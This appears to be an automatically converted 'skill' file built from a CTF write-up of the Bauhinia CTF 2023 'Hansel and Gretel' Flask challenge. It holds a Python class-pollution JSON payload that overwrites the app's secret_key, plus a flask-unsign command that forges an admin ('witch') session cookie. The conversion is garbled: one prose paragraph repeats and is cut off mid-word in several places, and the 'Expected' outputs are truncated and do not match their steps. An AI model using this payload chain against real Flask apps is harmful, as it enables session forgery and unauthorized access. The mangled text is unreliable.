---
id: challenge-hansel-and-gretel-da998b
name: Hansel and Gretel
description: 32 solves / 90 points Author: hollow Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆
category: web
triggers: [hansel and gretel, prototype_pollution, bauhinia ctf 2023, hansel, gretel]
tools: [python, strings, file, docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-1b7a4b99dedb
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Hansel and Gretel

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-1b7a4b99dedb.json` (`TECH-37DF9F19E5D85FB4`)
**Source validation:** `imported`

## When to use

- Hansel and Gretel
- prototype_pollution
- Bauhinia CTF 2023

## Steps

### 1. Enumeration

Home page: In here, we can view Hansel and Gretel's bulletin board, and there's a post called "Our First Adventure!". In this challenge, we can download a file: Dockerfile: This Docker image will install Python's Flask framework and run start.sh: Then, it'll run python3 /app/app.py every 10 minutes (600 seconds). In /app/app.py, we can see there's a few routes. Route /flag: When the Flask's session's user is witch, it'll render the flag's value from the environment variable. Hmm... Which means w

```bash
FROM ubuntu:20.04

ENV FLAG <REDACTED_FLAG>

RUN apt update && apt install -y python3 python3-pip
RUN pip3 install requests flask flask-session

RUN mkdir /app
COPY app /app
COPY start.sh /start.sh
RUN chmod 555 /start.sh

WORKDIR /app

CMD [ "/start.sh" ]
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|9:04:08(HKT)] └> file hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 20480 ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|9:04:10(HKT)] └> tar xf hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-

### 2. Enumeration (command 2)

Home page: In here, we can view Hansel and Gretel's bulletin board, and there's a post called "Our First Adventure!". In this challenge, we can download a file: Dockerfile: This Docker image will install Python's Flask framework and run start.sh: Then, it'll run python3 /app/app.py every 10 minutes (600 seconds). In /app/app.py, we can see there's a few routes. Route /flag: When the Flask's session's user is witch, it'll render the flag's value from the environment variable. Hmm... Which means w

```bash
#!/bin/bash
set -e
while true; do timeout 600 python3 /app/app.py ; done
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|9:04:08(HKT)] └> file hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 20480 ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|9:04:10(HKT)] └> tar xf hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-

### 3. Enumeration (command 3)

Home page: In here, we can view Hansel and Gretel's bulletin board, and there's a post called "Our First Adventure!". In this challenge, we can download a file: Dockerfile: This Docker image will install Python's Flask framework and run start.sh: Then, it'll run python3 /app/app.py every 10 minutes (600 seconds). In /app/app.py, we can see there's a few routes. Route /flag: When the Flask's session's user is witch, it'll render the flag's value from the environment variable. Hmm... Which means w

```python
@app.route("/load_bulletins", methods=["POST"])
def load_bulletins():
    return bulletin_board.load(), 200, {"Content-Type": "application/json"}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|9:04:08(HKT)] └> file hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 20480 ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|9:04:10(HKT)] └> tar xf hansel-and-gretel_041a7127b7f1d72ff210f3168158baed.tar.gz ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-

### 4. Exploitation

Let's test it locally! app_modified.py: In here, I added a new route called /check, and it'll render and print out the Flask's secret's value. Currently the Flask's secret is a 32 bits of random strings. To overwrite it, we can send the following class pollution payload to /save_bulletins POST route: Then, check the secret's value: Nice! We successfully overwritten the Flask's secret! Let's do it again on the challenge's instance! Then copy the session cookie's value and decode it via flask-unsi Documented artifact: { "new_content": [ { "title": "foobar", "text": "blah" } ], "__class__": { "__init__": { "__globals__": { "__loader__": { "__init__": { "__globals__": { "sys": { "modules": { "__main__": { "app": { "secret_key": "pwned" } } } } } } }

**Expected:** [...] @app.route("/check") def checkIsPolluted(): print(bulletin_board.__class__.__init__.__globals__['__loader__'].__init__.__globals__['sys'].modules['__main__'].app.secret_key) return render_template("template.html", status=200, message=app.config["SECRET_KEY"]) if __name__ == "__main__": app.run(host="0.0.0.0", port="3000", debug=True) ... ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel/chall/app)-[2023.08.21|10:19:38(HKT)] └> python3 app_modified.py * Serving Flask app 'app

### 5. Exploitation (command 2)

Let's test it locally! app_modified.py: In here, I added a new route called /check, and it'll render and print out the Flask's secret's value. Currently the Flask's secret is a 32 bits of random strings. To overwrite it, we can send the following class pollution payload to /save_bulletins POST route: Then, check the secret's value: Nice! We successfully overwritten the Flask's secret! Let's do it again on the challenge's instance! Then copy the session cookie's value and decode it via flask-unsi

```bash
┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel)-[2023.08.21|10:28:09(HKT)]
└> flask-unsign --sign --cookie "{'user': 'witch'}" --secret 'pwned'
eyJ1c2VyIjoid2l0Y2gifQ.ZOLLvQ.2dNDxgmb-KruQMGetUJEUyDsQrU
```

**Expected:** [...] @app.route("/check") def checkIsPolluted(): print(bulletin_board.__class__.__init__.__globals__['__loader__'].__init__.__globals__['sys'].modules['__main__'].app.secret_key) return render_template("template.html", status=200, message=app.config["SECRET_KEY"]) if __name__ == "__main__": app.run(host="0.0.0.0", port="3000", debug=True) ... ┌[siunam♥Mercury]-(~/ctf/Bauhinia-CTF-2023/Web/Hansel-and-Gretel/chall/app)-[2023.08.21|10:19:38(HKT)] └> python3 app_modified.py * Serving Flask app 'app

## Placeholders to review

`FROM`, `ENV`, `REDACTED_FLAG`, `RUN`, `COPY`, `WORKDIR`, `CMD`, `POST`, `HKT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
